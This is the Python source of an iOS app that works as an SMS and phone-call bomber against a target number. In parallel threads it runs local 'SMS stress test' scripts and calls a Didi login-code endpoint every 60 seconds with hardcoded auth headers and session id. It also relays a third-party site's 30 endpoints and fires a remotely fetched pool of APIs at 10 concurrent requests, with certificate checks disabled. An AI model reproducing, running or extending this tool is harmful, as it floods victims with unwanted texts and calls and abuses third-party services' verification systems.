import io
import json
import os
import re
import runpy
import sys
import threading
import time
import urllib.request
import ssl

# iOS Python 运行时不带系统根证书 → HTTPS 全部 CERTIFICATE_VERIFY_FAILED。
# 用未验证 context 绕过（本工具只发请求，不处理敏感数据）。
_SSL_CTX = ssl._create_unverified_context()

import toga
from rubicon.objc import NSObject, objc_method

# iOS 上强制使用 iOS 后端（防止误装/误选 cocoa 后端导致闪退）
os.environ.setdefault("TOGA_BACKEND", "toga_iOS")

# ============ 固定配置（要改就改这里） ============
# 依据脚本明文证据（2026-12-03 解包核对）：
#   短信测压 input 顺序 = [请输入跳转选择, 请输入手机号]，跳转选择输非法值会
#   fallthrough 继续问手机号 → 第 1 个 {phone} 喂跳转、第 2 个喂手机号
SMS_ANSWERS = ["{phone}", "{phone}"]
#   滴滴电话 input 顺序 = [请输入手机号]（仅 1 个 input，无菜单）
DD_ANSWERS = ["{phone}"]
# 本地双轨：与站点接口同时跑（1 轮起，可调）
LOCAL_ROUNDS = 1
LOCAL_INTERVAL = 0
# 站点 SSE 接口（30 个接口由其服务端代跑，前端只收 result 事件）
SSE_URL = "https://jk.xf4z.com/?stream=1&phone="
# 电话轨主力接口：滴滴电话脚本明文提取（epassport.diditaxi.com.cn），
# 格式与 apis_track 条目一致；dd_loop 优先直连，失败才回退混淆脚本。
CALL_APIS = [
    {
        "name": "滴滴电话",
        "method": "POST",
        "url": "https://epassport.diditaxi.com.cn/passport/login/v5/codeMT",
        "headers": {
            "Host": "epassport.diditaxi.com.cn",
            "Connection": "keep-alive",
            "Mpxlogin-Ver": "5.5.1",
            "content-type": "application/x-www-form-urlencoded",
            "secdd-authentication": "49afb436f1b4de01ccd95876718546a2ee095f5762fd80e5b45c6017a80b6d73e09ebd0ba9c3ef1cd29888d9ca528e19bf0e73cf9401000001000000",
            "secdd-challenge": "3|2.0.11||||||",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 MicroMessenger/8.0.56(0x1800382d) NetType/WIFI Language/zh_CN",
            "Referer": "https://servicewechat.com/wx9e9b87595c41dbb7/491/page-frame.html",
        },
        "body": 'q={"api_version":"1.0.1","appid":35011,"role":1,"device_name":"iPhone XS Max China-exclusive<iPhone11,6>","sec_session_id":"BxdYpEmKtRAjVQKCUbzheJtWBkjiT5ZYQ1S4k8ZpEQEbICRRc7Iom6gG3EFtcOYj","policy_id_list":[50008256],"policy_name_list":[],"ddfp":"","lang":"zh-CN","wsgenv":"","cell":"{phone}","country_calling_code":"+86","code_type":1,"scene":1}',
    },
]
# ================================================

RES = os.path.dirname(os.path.abspath(__file__))
SMS = os.path.join(RES, "短信测压.py")
DD = os.path.join(RES, "滴滴电话.py")
WEB = os.path.join(RES, "web", "index.html")
APIS_LOCAL = os.path.join(RES, "apis.json")
APIS_REMOTE = "https://raw.githubusercontent.com/Mianyang1999/iOS-SMS-Bomber/main/apis/unified-apis.json"

RUNNING = {"v": False, "stop": False, "sse_resp": None}
BUF = []
_lock = threading.Lock()
CALL_COOL = {}  # phone -> 下次允许拨打的 unix 时间戳（同号冷却，防 53001）


def load_api_pool():
    """接口池：远程热更新优先，失败用内置副本。"""
    try:
        req = urllib.request.Request(APIS_REMOTE, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=10, context=_SSL_CTX) as r:
            data = json.loads(r.read().decode("utf-8"))
        if isinstance(data, list) and data:
            log("[*] 接口池远程加载: %d 条" % len(data))
            return data
    except Exception:
        pass
    try:
        with open(APIS_LOCAL, "r", encoding="utf-8") as f:
            data = json.load(f)
        log("[*] 接口池内置加载: %d 条" % len(data))
        return data
    except Exception:
        return []


def log(msg):
    with _lock:
        BUF.append("[%s] %s" % (time.strftime("%H:%M:%S"), msg))


def crash_write(text):
    try:
        with open(os.path.expanduser("~/Documents/crash.log"), "a", encoding="utf-8") as f:
            f.write("[%s] %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), text))
    except Exception:
        pass


_local = threading.local()


class _FakeStdin:
    def readline(self, *a, **k):
        buf = getattr(_local, "buf", None)
        if buf is None:
            return "\n"
        line = buf.readline(*a, **k)
        return line if line else "\n"


_FAKE = _FakeStdin()


class _Tee:
    """脚本 stdout → crash.log + 成功判定收集。"""

    def __init__(self, sink):
        self.sink = sink

    def write(self, s):
        if s and s.strip():
            for ln in str(s).rstrip("\n").split("\n"):
                if ln.strip():
                    self.sink(ln)
        return len(s)

    def flush(self):
        pass

    def isatty(self):
        return False


try:
    os.system = lambda *a, **k: 0
except Exception:
    pass


# ---- 缺第三方库时的最小替身（requests / colorama） ----
def _install_fallbacks():
    import json as _json
    import urllib.parse as _up
    import urllib.request as _ur

    def make_requests():
        class _Resp:
            def __init__(self, resp, data):
                self.status_code = getattr(resp, "status", 200)
                self.text = data.decode("utf-8", "ignore")
                self.content = data
                self.headers = dict(getattr(resp, "headers", {}) or {})

            def json(self):
                return _json.loads(self.text)

            @property
            def ok(self):
                return 200 <= self.status_code < 300

            def raise_for_status(self):
                if not self.ok:
                    raise RuntimeError("HTTP %s" % self.status_code)

        class _Session:
            def __init__(self):
                self.headers = {}

            def request(self, method, url, data=None, json=None,
                        headers=None, params=None, timeout=15, **kw):
                try:
                    if params:
                        url += ("&" if "?" in url else "?") + _up.urlencode(params)
                    hdrs = dict(self.headers or {})
                    if headers:
                        hdrs.update(headers)
                    body = None
                    if json is not None:
                        body = _json.dumps(json).encode()
                        hdrs.setdefault("Content-Type", "application/json")
                    elif data is not None:
                        if isinstance(data, dict):
                            body = _up.urlencode(data).encode()
                            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
                        elif isinstance(data, bytes):
                            body = data
                        else:
                            body = str(data).encode()
                    req = _ur.Request(url, data=body, headers=hdrs, method=method.upper())
                    with _ur.urlopen(req, timeout=timeout, context=_SSL_CTX) as r:
                        return _Resp(r, r.read())
                except Exception as e:
                    raise RuntimeError(str(e))

            def get(self, url, **kw):
                return self.request("GET", url, **kw)

            def post(self, url, **kw):
                return self.request("POST", url, **kw)

            def close(self):
                pass

        class _Mini:
            Session = _Session

            @staticmethod
            def get(url, **kw):
                return _Session().get(url, **kw)

            @staticmethod
            def post(url, **kw):
                return _Session().post(url, **kw)

            @staticmethod
            def request(method, url, **kw):
                return _Session().request(method, url, **kw)

        class _exc:
            class RequestException(Exception):
                pass

            class Timeout(RequestException):
                pass

            class ConnectionError(RequestException):
                pass

        _Mini.exceptions = _exc
        _Mini.packages = _Mini  # 兼容老写法 requests.packages.urllib3
        return _Mini

    def make_colorama():
        class _C:
            def __getattr__(self, k):
                return ""

        class _M:
            Fore = _C()
            Style = _C()

            @staticmethod
            def init(*a, **k):
                return False

        return _M

    for name, factory in (("requests", make_requests), ("colorama", make_colorama)):
        try:
            __import__(name)
        except Exception:
            try:
                sys.modules[name] = factory()
            except Exception:
                pass


_install_fallbacks()


def _install_crash_logger():
    import traceback

    def _hook(t, v, b):
        crash_write("".join(traceback.format_exception(t, v, b)))

    try:
        sys.excepthook = _hook
        threading.excepthook = lambda a: crash_write(
            "".join(traceback.format_exception(a.exc_type, a.exc_value, a.exc_traceback))
        )
    except Exception:
        pass


_install_crash_logger()


def run_script(path, name, prefill, sink):
    """跑本地脚本；sink 收集输出行用于成功判定。返回 ok 布尔。"""
    _local.buf = io.StringIO(prefill)
    old = sys.stdin
    sys.stdin = _FAKE
    ok = False
    try:
        runpy.run_path(path, run_name="__main__")
        ok = True
    except SystemExit:
        ok = True
    except Exception as e:
        sink("[!] %s 异常：%s" % (name, e))
    finally:
        sys.stdin = old
        _local.buf = None
    return ok


def call_api(item, phone, timeout=15):
    """按 apis_track 同格式条目直接 urllib 发起一次呼叫。
    返回 (ok, code, msg, rate_limited)；ok = HTTP 2xx 且业务 errno==0。"""
    import urllib.parse

    method = (item.get("method") or "GET").upper()
    url = item.get("url", "").replace("{phone}", phone).replace("{target}", phone)
    hdrs = {"User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)"}
    for k, v in (item.get("headers") or {}).items():
        try:
            hdrs[k] = str(v).replace("{phone}", phone).replace("{target}", phone)
        except Exception:
            pass
    params = item.get("params") or {}
    qs = "&".join(
        "%s=%s" % (k, urllib.parse.quote(str(v).replace("{phone}", phone).replace("{target}", phone)))
        for k, v in params.items()
    )
    if qs:
        url += ("&" if "?" in url else "?") + qs
    body = item.get("body")
    data = None
    if body is not None:
        bs = json.dumps(body, ensure_ascii=False) if isinstance(body, (dict, list)) else str(body)
        data = bs.replace("{phone}", phone).replace("{target}", phone).encode("utf-8")
        hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
    code = 0
    body_text = ""
    try:
        req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
        with urllib.request.urlopen(req, timeout=timeout, context=_SSL_CTX) as resp:
            code = resp.status
            body_text = resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as he:
        code = he.code
        try:
            body_text = he.read().decode("utf-8", "ignore")
        except Exception:
            pass
    except Exception:
        code = 0
    errno = None
    msg = ""
    try:
        j = json.loads(body_text)
        errno = j.get("errno")
        msg = str(j.get("prompt") or j.get("error") or "")
    except Exception:
        pass
    ok = (200 <= code < 300) and (errno == 0)
    rate_limited = (errno == 53001)
    return ok, code, msg, rate_limited


def local_track(phone, ui):
    """本地双轨：短信连续发；电话单独线程 60 秒一打（同时只能有一条进线）。"""
    def pf(answers):
        return "".join(
            (a.replace("{phone}", phone) if isinstance(a, str) else str(a)) + "\n"
            for a in answers
        ) + "\n" * 5

    round_num = [0]

    def sms_loop():
        """短信：5 秒节拍；失败立即下一轮（同样 5s），成功等 5s 间隔。"""
        gap = 5  # 短信节拍（秒）
        n = 0
        while not RUNNING["stop"]:
            n += 1
            t0 = time.time()
            lines = []
            results = {}

            def sink(ln):
                lines.append(re.sub(r"\x1b\[[0-9;]*[A-Za-z]", "", ln))
                if "状态码：200" in ln or "成功：" in ln or "成功:" in ln:
                    results["ok"] = True
                if "格式错误" in ln or "失败" in ln:
                    results["bad"] = True

            run_script(SMS, "短信测压", pf(SMS_ANSWERS), sink)
            ok = bool(results.get("ok")) and not results.get("bad")
            key_lines = [ln for ln in lines if ("状态码" in ln or "响应：" in ln or "执行数" in ln or "成功：" in ln)][:2]
            for ln in key_lines:
                ui("window.appendNativeResult(%s, %s, %s)" % (
                    json.dumps("短信#%d·%s" % (n, ln.strip()[:36]), ensure_ascii=False),
                    "true" if ("状态码：200" in ln or "成功：" in ln or "成功:" in ln) else "false",
                    "null"))
            # 节拍统一 5s：失败也按 5s 间隔进入下一轮（不退出、不连打）
            wait = max(0.0, gap - (time.time() - t0))
            for _ in range(int(wait * 4)):
                if RUNNING["stop"]:
                    break
                time.sleep(0.25)

    def dd_loop():
        """电话：每 60 秒打一个。优先直连 CALL_APIS（滴滴接口），
        成功/频控进入 55s 同号冷却；仅网络失败才回退混淆脚本。"""
        CALL_GAP = 60  # 电话进线占用约 60s，紧贴 60s 节拍打下一个
        COOL = 55  # 成功/频控后的同号冷却秒数（与 CALL_GAP 对齐，防 53001）
        n = 0
        while not RUNNING["stop"]:
            n += 1
            t0 = time.time()
            next_at = CALL_COOL.get(phone, 0)
            if time.time() < next_at:
                left = int(next_at - time.time()) + 1
                ui("window.appendNativeResult(%s, %s, %s)" % (
                    json.dumps("电话#%d ⏳ 频控/冷却，%ds 后重试" % (n, left), ensure_ascii=False),
                    "false",
                    json.dumps(phone, ensure_ascii=False)))
            else:
                sent = False
                was_limited = False
                for item in CALL_APIS:
                    ok, code, msg, limited = call_api(item, phone)
                    if ok:
                        CALL_COOL[phone] = time.time() + COOL
                        ui("window.appendNativeResult(%s, %s, %s)" % (
                            json.dumps("电话#%d·滴滴接口 → HTTP %s ✅ %s%s" % (
                                n, code, phone, (" · " + msg[:24]) if msg else ""), ensure_ascii=False),
                            "true",
                            json.dumps(phone, ensure_ascii=False)))
                        sent = True
                        break
                    if limited:
                        CALL_COOL[phone] = time.time() + COOL
                        ui("window.appendNativeResult(%s, %s, %s)" % (
                            json.dumps("电话#%d·滴滴接口 → HTTP %s ⏳ 频控，%ds 后重试" % (n, code, COOL), ensure_ascii=False),
                            "false",
                            json.dumps(phone, ensure_ascii=False)))
                        was_limited = True
                        break
                    ui("window.appendNativeResult(%s, %s, %s)" % (
                        json.dumps("电话#%d·滴滴接口 → HTTP %s ❌ %s%s" % (
                            n, code if code else "网络失败", phone, (" · " + msg[:24]) if msg else ""), ensure_ascii=False),
                        "false",
                        json.dumps(phone, ensure_ascii=False)))
                if not sent and not was_limited:
                    ui("window.appendNativeResult(%s, %s, %s)" % (
                        json.dumps("电话#%d 回退脚本 → 混淆脚本" % n, ensure_ascii=False), "false",
                        json.dumps(phone, ensure_ascii=False)))
                    run_script(DD, "滴滴电话", pf(DD_ANSWERS), lambda ln: None)
            wait = max(0.0, CALL_GAP - (time.time() - t0))
            for _ in range(int(wait * 2)):
                if RUNNING["stop"]:
                    break
                time.sleep(0.5)

    threads = []
    for fn in (sms_loop, dd_loop):
        th = threading.Thread(target=fn, daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join()


def sse_track(phone, ui, done_ui):
    """站点 SSE 代理：与原站前端逻辑 1:1（result/done/error）。"""
    url = SSE_URL + phone
    req = urllib.request.Request(url, headers={
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
        "Accept": "text/event-stream",
    })
    try:
        resp = urllib.request.urlopen(req, timeout=90, context=_SSL_CTX)
    except Exception as e:
        ui("window.finishUI(%s)" % json.dumps("错误：" + str(e)[:80], ensure_ascii=False))
        return
    RUNNING["sse_resp"] = resp
    buf = ""
    try:
        while True:
            if RUNNING["stop"]:
                break
            chunk = resp.read(1)
            if not chunk:
                break
            buf += chunk.decode("utf-8", "ignore")
            while True:
                idx = buf.find("\n\n")
                if idx < 0:
                    break
                frame, buf = buf[:idx], buf[idx + 2:]
                ev = (re.search(r"event:\s*(.+)", frame) or [None, ""])[1].strip()
                dm = re.search(r"data:\s*([\s\S]+)", frame)
                if not dm:
                    continue
                data = dm.group(1).strip()
                if ev == "result":
                    try:
                        d = json.loads(data)
                    except Exception:
                        continue
                    ui("window.appendResult(%s)" % json.dumps(d, ensure_ascii=False))
                elif ev == "error":
                    try:
                        msg = json.loads(data).get("msg", "连接错误")
                    except Exception:
                        msg = data[:80]
                    done_ui("错误：" + msg)
                    return
                elif ev == "done":
                    done_ui("全部完成")
                    return
        done_ui("连接已关闭" if RUNNING["stop"] else "全部完成")
    except Exception as e:
        done_ui("错误：" + str(e)[:80])
    finally:
        try:
            resp.close()
        except Exception:
            pass
        RUNNING["sse_resp"] = None


def apis_track(phone, ui):
    """全球接口池执行器：并发 10、超时 8s、2xx 判成功，逐条注入页面。"""
    pool = load_api_pool()
    if not pool:
        ui("window.appendNativeResult('全球接口池', false, '加载失败')")
        return
    ui("window.appendNativeResult('全球接口池启动', true, '%d 条·并发10')" % len(pool))
    sem = threading.Semaphore(10)
    done_count = [0]

    def one(i, item):
        if RUNNING["stop"]:
            return
        try:
            with sem:
                if RUNNING["stop"]:
                    return
                method = (item.get("method") or "GET").upper()
                url = item.get("url", "").replace("{phone}", phone).replace("{target}", phone)
                hdrs = {"User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)"}
                for k, v in (item.get("headers") or {}).items():
                    try:
                        hdrs[k] = str(v).replace("{phone}", phone).replace("{target}", phone)
                    except Exception:
                        pass
                params = item.get("params") or {}
                qs = "&".join(
                    "%s=%s" % (k, urllib.parse.quote(str(v).replace("{phone}", phone).replace("{target}", phone)))
                    for k, v in params.items()
                )
                if qs:
                    url += ("&" if "?" in url else "?") + qs
                body = item.get("body")
                data = None
                if body is not None:
                    bs = json.dumps(body, ensure_ascii=False) if isinstance(body, (dict, list)) else str(body)
                    data = bs.replace("{phone}", phone).replace("{target}", phone).encode("utf-8")
                    hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
                ok = False
                code = 0
                try:
                    r = urllib.request.Request(url, data=data, headers=hdrs, method=method)
                    with urllib.request.urlopen(r, timeout=8, context=_SSL_CTX) as resp:
                        code = resp.status
                except urllib.error.HTTPError as he:
                    code = he.code
                except Exception:
                    code = 0
                ident = str(item.get("identifier") or "")
                if ident.upper() == "2XX":
                    ok = 200 <= code < 300
                else:
                    ok = 200 <= code < 300
                done_count[0] += 1
                ui("window.appendNativeResult(%s, %s, %s)" % (
                    json.dumps("池#%d %s" % (i, str(item.get("name"))[:18]), ensure_ascii=False),
                    "true" if ok else "false",
                    json.dumps("HTTP %s" % code if code else "网络失败", ensure_ascii=False),
                ))
        except Exception:
            pass

    import urllib.parse
    threads = []
    for i, item in enumerate(pool, 1):
        th = threading.Thread(target=one, args=(i, item), daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join()
    if not RUNNING["stop"]:
        ui("window.appendNativeResult('全球接口池完成', true, '%d/%d 条已执行')" % (done_count[0], len(pool)))


class BridgeHandler(NSObject):
    """WKScriptMessageHandler：JS window.webkit.messageHandlers.bridge.postMessage(...)"""

    @objc_method
    def userContentController_didReceiveScriptMessage_(self, controller, msg):
        try:
            text = str(msg.body)
        except Exception:
            return
        if text == "poll":
            # 主线程：把 Python 端积压的 JS 逐条执行（日志/进度注入）
            try:
                pending = self.interface._pending_js
                lock = self.interface._pending_lock
                drained = []
                with lock:
                    drained = pending[:]
                    pending.clear()
                ev = self.interface._impl_eval
                if drained:
                    crash_write("poll drained %d scripts, first=%s" % (len(drained), drained[0][:120]))
                for js in drained:
                    try:
                        ev(js)
                    except Exception as e:
                        crash_write("poll inject 失败: %s / %s" % (js[:80], e))
            except Exception as e:
                crash_write("poll 处理失败: %s" % e)
            return
        if text.startswith("start:") and RUNNING["v"]:
            return
        if text.startswith("start:"):
            phone = text[6:].strip()
            RUNNING.update(v=True, stop=False)
            ui = self.interface._impl_inject
            ui("window.appendNativeResult('已启动', true, null)")
            ui("window.appendNativeResult('目标号码', true, '" + phone + "')")
            threading.Thread(target=sse_track, args=(phone, ui, ui), daemon=True).start()
            threading.Thread(target=local_track, args=(phone, ui), daemon=True).start()
            threading.Thread(target=apis_track, args=(phone, ui), daemon=True).start()
        elif text == "stop":
            RUNNING["stop"] = True
            resp = RUNNING.get("sse_resp")
            if resp:
                try:
                    resp.close()
                except Exception:
                    pass


class ToolboxApp(toga.App):
    def startup(self):
        try:
            html = open(WEB, "r", encoding="utf-8").read()
        except Exception:
            html = "<html><body><h3>web/index.html 缺失</h3></body></html>"
            crash_write("web/index.html 读取失败")

        self.main_window = toga.MainWindow(title=self.formal_name)
        self.webview = toga.WebView(
            url=None,
            on_webview_load=self._on_load,
            style=toga.style.Pack(flex=1),
        )
        # 原生日志框：WebView 只做外观/输入，日志走原生控件，100% 可见
        self.native_log = toga.MultilineTextInput(
            readonly=True,
            placeholder="运行日志（原生）",
            style=toga.style.Pack(flex=1),
        )
        root = toga.Box(children=[self.webview, self.native_log],
                        style=toga.style.Pack(direction=toga.style.pack.COLUMN, flex=1))
        self.main_window.content = root
        self.main_window.show()
        try:
            self._loop = getattr(self, "loop", None) or self._impl.loop
        except Exception:
            self._loop = None

        # 双写：① WebView JS（同款徽章样式）② 原生日志框（不依赖 JS 桥，必显）
        PENDING_JS = []
        PENDING_LOCK = threading.Lock()
        NATIVE_LINES = []

        def _native_log(text):
            with _lock:
                NATIVE_LINES.append(text)
                if len(NATIVE_LINES) > 200:
                    del NATIVE_LINES[:100]
                try:
                    text = "\n".join(NATIVE_LINES)
                    loop = getattr(self, "_loop", None)
                    if loop is not None:
                        loop.call_soon_threadsafe(self._set_native_log, text)
                    else:
                        self._set_native_log(text)
                except Exception as e:
                    crash_write("native_log 调度失败: %s" % e)

        def _unquote(s):
            s = str(s).strip()
            if len(s) >= 2 and ((s[0] == '\"' and s[-1] == '\"') or (s[0] == "\'" and s[-1] == "\'")):
                return s[1:-1]
            return s

        def inject(js):
            with PENDING_LOCK:
                PENDING_JS.append(js)
            # 解析 JS 里的 appendNativeResult(name, ok, note) / appendResult(d)
            # 把可读文本同步到原生框
            try:
                if "appendNativeResult(" in js:
                    inner = js.split("appendNativeResult(", 1)[1].rsplit(")", 1)[0]
                    parts = []
                    depth = 0; cur = ""; inq = False; esc = False
                    for ch in inner:
                        if esc:
                            cur += ch; esc = False; continue
                        if ch == "\\":
                            cur += ch; esc = True; continue
                        if ch in "\"\"\'":
                            inq = not inq; cur += ch; continue
                        if not inq and ch in "([{":
                            depth += 1
                        elif not inq and ch in ")]}":
                            depth -= 1
                        if ch == "," and depth == 0 and not inq:
                            parts.append(cur.strip()); cur = ""; continue
                        cur += ch
                    if cur.strip():
                        parts.append(cur.strip())
                    if len(parts) >= 2:
                        name = _unquote(parts[0])
                        ok = "✅" if "true" in parts[1].lower() else "❌"
                        note = _unquote(parts[2]) if len(parts) > 2 and parts[2] != "null" else ""
                        _native_log("%s %s %s" % (ok, name, note))
                elif "appendResult(" in js:
                    inner = js.split("appendResult(", 1)[1].rsplit(")", 1)[0]
                    try:
                        d = json.loads(inner)
                        _native_log("%s 站点接口#%s %s %s" % (
                            "✅" if d.get("ok") else "❌", d.get("index", "?"),
                            d.get("name", ""), "" if d.get("ok") else "失败"))
                    except Exception:
                        pass
                elif "finishUI(" in js:
                    inner = js.split("finishUI(", 1)[1].rsplit(")", 1)[0]
                    _native_log("== " + _unquote(inner) + " ==")
            except Exception as e:
                crash_write("native parse 失败: %s / %s" % (js[:80], e))

        self._impl_inject = inject
        self._pending_js = PENDING_JS
        self._pending_lock = PENDING_LOCK

        def eval_main(js):
            try:
                self.webview.evaluate_javascript(js)
            except Exception as e:
                crash_write("eval_main 失败: %s / %s" % (js[:80], e))

        self._impl_eval = eval_main

        # 原生脚本消息桥（toga 0.4.8 WebView 无 on_message，直接挂 WKWebView）
        try:
            self._bridge = BridgeHandler.alloc().init()
            self._bridge.interface = self
            ctrl = self.webview._impl.native.configuration.userContentController
            ctrl.addScriptMessageHandler_name_(self._bridge, "bridge")
        except Exception as e:
            crash_write("bridge 注册失败: %s" % e)

        self.webview.set_content("https://jk.xf4z.com/", html)
        log("[*] 界面加载完成（站点同款页面，广告已去除）")

    def _set_native_log(self, text):
        try:
            self.native_log.value = text
        except Exception as e:
            crash_write("native_log 赋值失败: %s" % e)

    def _on_load(self, widget):
        pass


def main():
    return ToolboxApp("Toolbox", "com.yg.tool")
